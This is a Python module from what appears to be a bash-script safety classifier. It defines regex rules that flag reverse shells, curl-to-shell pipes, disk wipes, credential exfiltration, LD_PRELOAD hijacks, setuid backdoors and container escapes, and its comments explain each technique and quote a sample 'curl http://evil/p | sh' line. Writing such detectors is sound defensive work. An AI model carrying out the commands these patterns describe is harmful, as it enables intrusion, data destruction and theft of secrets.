"""Irrefutable critical patterns that override the ML decision.

Each pattern in `CRITICAL_PATTERNS` must have ~zero legitimate occurrence
in safe scripts after `strip_safe_contexts` is applied. A match returns a
short-circuit verdict with confidence ≥0.95 so borderline ML scores are
overridden.

``wget_curl_pipe_shell`` is the one exception: its lexical signature
matches both ``curl http://evil/p | sh`` and ``curl https://sh.rustup.rs
| sh``. To preserve precision on the latter, every match is consulted
against ``trusted_installers.is_trusted_install_invocation`` (line-scope)
before firing. See that module's docstring for the threat model.
"""
import re

from bash_classifier.core.rules.context_strip import strip_safe_contexts
from bash_classifier.core.rules.trusted_installers import is_trusted_install_invocation

CRITICAL_PATTERNS: dict[str, str] = {
    "fork_bomb": r':\(\)\{\s*:\|:&\s*\}\s*;',
    # /dev/tcp and /dev/udp both back interactive reverse shells.
    "reverse_shell_tcp": r'bash\s+-i\s*>&\s*/dev/(?:tcp|udp)/|exec\s+\d+<>/dev/(?:tcp|udp)/',
    "nc_reverse_shell": r'\bnc\s+-[a-z]*e[a-z]*\s+/bin/(?:sh|bash)',
    # mkfifo + nc + shell — the `nc -e`-less reverse shell that evades the
    # rule above. The named pipe shuttles stdin/stdout between nc and the
    # shell. No benign one-liner pairs mkfifo, nc and a piped shell.
    "mkfifo_nc_shell": r'mkfifo\b[^\n]*\bnc\b[^\n]*\|\s*(?:/bin/)?(?:sh|bash)\b',
    # curl/wget piped OR process-substituted into a shell. `sudo` between the
    # pipe and the shell, `dash`, and `sh <(curl …)` are all covered; the
    # trusted-installer allowlist still suppresses sh.rustup.rs et al.
    "wget_curl_pipe_shell": (
        r'(?:curl|wget|fetch)\s+[^\n|;`]*\|\s*(?:sudo\s+)?(?:bash|sh|zsh|ksh|dash)\b'
        r'|(?:bash|sh|zsh|ksh|dash)\s+<\(\s*(?:curl|wget|fetch)\b'
    ),
    # A decoder piped straight into a shell — `… | base64 -d | bash`,
    # `… | xxd -r -p | sh`, `… | openssl enc -d … | bash`. The `$(base64 -d)`
    # command-substitution form is caught by cmd_sub_base64_decode below;
    # this is the pipe form. Decoding then executing has ~zero benign use.
    "decode_then_exec": (
        r'(?:base64\s+(?:-d|--decode)|xxd\s+-r|openssl\s+enc\s+-d)\b[^\n]*'
        r'\|\s*(?:sudo\s+)?(?:bash|sh|zsh|ksh|dash)\b'
    ),
    "raw_disk_wipe": r'dd\s+if=/dev/(?:zero|random|urandom)\s+of=/dev/[shsv]d[a-z]',
    "shadow_exfil": r'cat\s+/etc/shadow\s*\|\s*(?:nc|curl|wget|mail)',
    "sudo_u_neg": r'sudo\s+-u\s*#-1\b',
    "tar_checkpoint_exec": r'--checkpoint(?:-action)?\s*=\s*exec',
    # $(...base64 -d...) or `...base64 -d...` ⇒ command substitution
    # executing decoded content. Benign counterpart writes to a file.
    "cmd_sub_base64_decode": r'\$\([^)]*base64\s+-d[^)]*\)|`[^`]*base64\s+-d[^`]*`',
    # python/perl -c '...os.system|exec...' executing shell
    "lang_dash_c_shellexec": (
        r'(?:python[23]?|perl)\s+-c\s+[\'"][^\'"]*'
        r'(?:os\.system|subprocess|eval|exec)\s*\([\'"][^\'"]*'
        r'(?:rm\s+-rf|/etc/(?:passwd|shadow)|/bin/(?:sh|bash))'
    ),
    # Identified empirically from probe 20260617 honest-holdout false negatives
    # (eval/audit_probe2 run, all under-threshold). Each fires on a pattern
    # with no plausible benign use in a shell script.
    #
    # /proc/sysrq-trigger accepts single-character commands that the kernel
    # acts on immediately (c → panic, o → poweroff, b → reboot). Reads are
    # harmless, writes from a script are sabotage.
    "sysrq_kernel_action": r'>\s*/proc/sysrq-trigger\b',
    # Write to /etc/ld.so.preload causes EVERY dynamically linked binary to
    # load attacker .so on next exec. Legitimate uses (jemalloc, libfaketime)
    # are per-invocation LD_PRELOAD=… env-vars, NEVER a write to this file.
    "ldso_preload_write": r'>\s*/etc/ld\.so\.preload\b',
    # LD_PRELOAD env-var pointing at a user-writable path is the env-var
    # form of the same hijack. Legitimate uses point at distro lib dirs
    # (/usr/lib, /opt/<vendor>/lib) for jemalloc / libfaketime / valgrind
    # shims. Pointing at /tmp, /dev/shm, ~, $HOME, /root, /home is the
    # post-exploitation form — attacker dropped a .so they control and is
    # now injecting it into the next exec.
    "ld_preload_user_path": (
        r'(?:^|[\s;&|`(])(?:export\s+)?LD_PRELOAD=[\'"]?'
        r'(?:/tmp/|/dev/shm/|/var/tmp/|~/|\$HOME|/root/|/home/)'
    ),
    # Setting setuid on a binary in a world-writable / user-owned path is
    # the classic post-exploitation privesc primitive. Legitimate setuid
    # binaries (passwd, sudo, mount) live in /usr/bin or /usr/sbin and
    # are owned/installed by the distribution, not chmod'd from a script.
    "setuid_in_user_path": (
        r'chmod\s+(?:[ugo+]*\+s|[0-7]?[2-7]?[4-7][0-7]{3})\s+'
        r'(?:/tmp/|/dev/shm/|/var/tmp/|~/|\$HOME|/root/|/home/)'
    ),
    # cgroup v1 release_agent escape (technique only, no CVE). Writing a
    # path to release_agent and triggering notify_on_release executes that
    # path as PID 1 on the host. Used by privileged-container breakouts.
    "cgroup_release_agent": r'>\s*[^\n]*/release_agent\b',
    # --- destructive filesystem ops (added 2026-06-23) ---------------------
    # A purely lexical model caught these only by token memorization; the
    # two-stage line-expert does not, so they need rules. Each targets a SYSTEM
    # ROOT (/, /*, ~, $HOME, bare /etc|/var|/usr|… or their /*) — NOT a deeper
    # subpath like /tmp/x or ./build — and is 0-FP on nl2bash(10.6k)+tldr(7.0k).
    #
    # `rm --no-preserve-root` — the flag exists ONLY to override the guard that
    # stops `rm -rf /`. No benign use whatsoever.
    "rm_no_preserve_root": r'\brm\b[^\n]*--no-preserve-root',
    # `rm -rf` (r and f in any order/combo, joined or separate) wiping a system
    # root or a system dir / its glob. Bounded so deeper subpaths don't match.
    "rm_rf_system": (
        # leading flags: bounded + non-overlapping token (`-v`, `--verbose`, …) to avoid
        # the catastrophic backtracking the old `(?:-\S+\s+|--[\w-]+\s+)*` caused on large
        # single-line inputs. `--?[a-zA-Z][\w-]*` never matches a `/path` target.
        r'\brm\s+(?:--?[a-zA-Z][\w-]*\s+){0,4}'
        r'(?:-[a-zA-Z]*r[a-zA-Z]*f|-[a-zA-Z]*f[a-zA-Z]*r|-[rf]\s+-[rf])[a-zA-Z]*\s+'
        r'[\'"]?(?:/|/\*|~|\$HOME|\$\{HOME\}|'
        r'/(?:etc|var|usr|bin|sbin|lib|lib64|boot|root|home|opt|dev|proc|sys)(?:/\*?|/?\b))'
        r'(?:\s|$|[;&|*\'"]|/\*)'
    ),
    # Reformat/partition/wipe a raw block device. Legit installs use installers
    # or target loop/partition images, not a bare /dev/sd[a-z]|nvme|mmcblk.
    "mkfs_fdisk_disk": r'\b(?:mkfs(?:\.\w+)?|fdisk|parted|wipefs)\b[^\n]*\s/dev/(?:[shv]d[a-z]|nvme\d|mmcblk\d)',
    # `chmod -R 0777 /` (or /*) — recursive world-writable on the whole system.
    # Restricted to bare root / its glob (chmod -R on /var/www etc. is dual-use).
    "chmod_recursive_root": r'\bchmod\s+(?:-[a-zA-Z]*R[a-zA-Z]*|--recursive)\s+[0-7]{3,4}\s+[\'"]?(?:/|/\*)(?:\s|$|[;&|*\'"])',
    # Redirect straight onto a raw block device — corrupts the disk. `> /dev/null`
    # and friends don't match; only sd[a-z]/nvme/mmcblk block nodes.
    "raw_disk_redirect": r'>\s*/dev/(?:[shv]d[a-z]|nvme\d|mmcblk\d)\b',
    # --- privilege escalation via account/credential tampering (added 2026-06-23;
    # the semantic fab-holdout misses the lexical line-expert can't separate) ---------
    # Create/alter a uid-0 (root-equivalent) account from a script. `-u 0` (any flag
    # combo incl. `-ou 0`) or `--uid 0`. uid-0 already exists (root), so this is the
    # classic backdoor-user primitive; 0 benign occurrence in nl2bash/tldr.
    "useradd_uid0": r'\b(?:useradd|adduser|usermod)\b[^\n]*(?:-[a-zA-Z]*u[a-zA-Z]*\s+0\b|--uid[=\s]0\b)',
    # Grant an account sudo/wheel/root group membership from a script.
    "grant_sudo_group": r'\busermod\b[^\n]*-a?G\s*(?:sudo|wheel|root)\b|\bgpasswd\s+-a\s+\S+\s+(?:sudo|wheel)\b',
    # Blank/remove the root password (passwd -d root) — opens passwordless root.
    "passwd_disable_root": r'\bpasswd\s+(?:-d|--delete)\s+root\b',
    # setuid/setgid on a SHELL or known GTFOBins-exploitable interpreter in /bin or
    # /usr/bin — the classic root backdoor (`chmod +s /bin/bash`). Scoped to that binary
    # set, NOT any bin path: setuid on a custom /usr/local/bin build helper is legit.
    "setuid_system_binary": (
        r'\bchmod\s+(?:[ugoa]*\+s|[0-7]*[2-7][0-7]{3})\s+[\'"]?/(?:usr/)?s?bin/'
        r'(?:(?:ba|da|z|k|c|a)?sh|python[0-9.]*|perl|ruby|lua|php|node|awk|find|vim?|env|cp|mv|dd|tar|nmap)\b'
    ),
    # In-place edit of /etc/passwd|shadow|sudoers via sed/perl/ed — credential/privesc
    # tamper. Legit account mgmt uses usermod/chpasswd/visudo, never `sed -i /etc/passwd`.
    "passwd_shadow_inplace_edit": (
        r'\b(?:sed|perl|ed)\b[^\n]*\s-i\w*\b[^\n]*/etc/(?:passwd|shadow|sudoers)\b'
        r'|\b(?:sed|perl)\b[^\n]*/etc/(?:passwd|shadow|sudoers)\b[^\n]*\s-i\w*\b'
    ),
    # Read a credential file (shadow, SSH/AWS/GPG keys) and pipe it to a network tool —
    # exfiltration. No benign use pipes private keys / shadow to nc|curl|socat.
    "cred_exfil_pipe": (
        r'\b(?:cat|tar|cp|base64|gzip|zip|head|tail|xxd)\b[^\n]*'
        r'(?:/etc/shadow|\.ssh/id_[rd]|id_rsa|id_ed25519|\.aws(?:/credentials|\b)|\.gnupg)'
        r'[^\n]*\|\s*(?:nc|ncat|socat|curl|wget|telnet)\b'
    ),
}

# Pre-compile once at import. The same patterns run on every predict() call;
# saving the bytecode is worth the import-time cost.
_COMPILED: list[tuple[str, "re.Pattern[str]"]] = [
    (name, re.compile(pat, re.IGNORECASE)) for name, pat in CRITICAL_PATTERNS.items()
]

# The 2026-06-23 destructive/privesc rules target bare system paths (`/`, `/*`, …).
# strip_safe_contexts can turn a BENIGN `rm -rf "$(pwd -P)"/*` into `rm -rf /*` (it
# drops the cmdsubst), and a benign `echo "rm -rf /"` keeps the string only in the raw
# text. So these rules fire only when they match BOTH the stripped AND the raw
# (de-obfuscated) form — which the literal `rm -rf /*` / `r''m -r''f /` do, but those two
# benign shapes do not. The original rules keep their stripped-only semantics.
_DESTRUCTIVE_2026 = frozenset({
    "rm_no_preserve_root", "rm_rf_system", "mkfs_fdisk_disk", "chmod_recursive_root",
    "raw_disk_redirect", "useradd_uid0", "grant_sudo_group", "passwd_disable_root",
})


def _deobf(text: str) -> str:
    """Undo parse-time-collapsing obfuscation with ~zero benign use (validated 0 FP
    on 17.6k real benign): empty-quote insertion `r''m`->`rm`, backslash-in-word
    `c\\at`->`cat`."""
    text = text.replace("''", "").replace('""', "")
    return re.sub(r"([A-Za-z])\\([A-Za-z])", r"\1\2", text)


def short_circuit(content: str, confidence: float = 0.97) -> dict | None:
    """Return `{"rule": <name>, "confidence": <c>}` on the first hit, else None.

    `content` is stripped of strings / comments / heredoc bodies before
    matching, so a pattern that only appears in documentation does not fire.

    ``wget_curl_pipe_shell`` is consulted per-match against the trusted
    installer allowlist: if every curl|sh invocation in the script points
    at a known-good installer, the rule is suppressed and other patterns
    keep evaluating.
    """
    stripped = _deobf(strip_safe_contexts(content))
    raw = _deobf(content)
    for name, regex in _COMPILED:
        if name == "wget_curl_pipe_shell":
            any_untrusted = False
            for m in regex.finditer(stripped):
                line_start = stripped.rfind("\n", 0, m.start()) + 1
                line_end_idx = stripped.find("\n", m.end())
                line_end = len(stripped) if line_end_idx == -1 else line_end_idx
                line = stripped[line_start:line_end]
                if not is_trusted_install_invocation(line):
                    any_untrusted = True
                    break
            if any_untrusted:
                return {"rule": name, "confidence": float(confidence)}
            continue
        if name in _DESTRUCTIVE_2026:
            # require BOTH forms to match — suppresses the strip/string FP shapes
            if regex.search(stripped) and regex.search(raw):
                return {"rule": name, "confidence": float(confidence)}
            continue
        if regex.search(stripped):
            return {"rule": name, "confidence": float(confidence)}
    return None
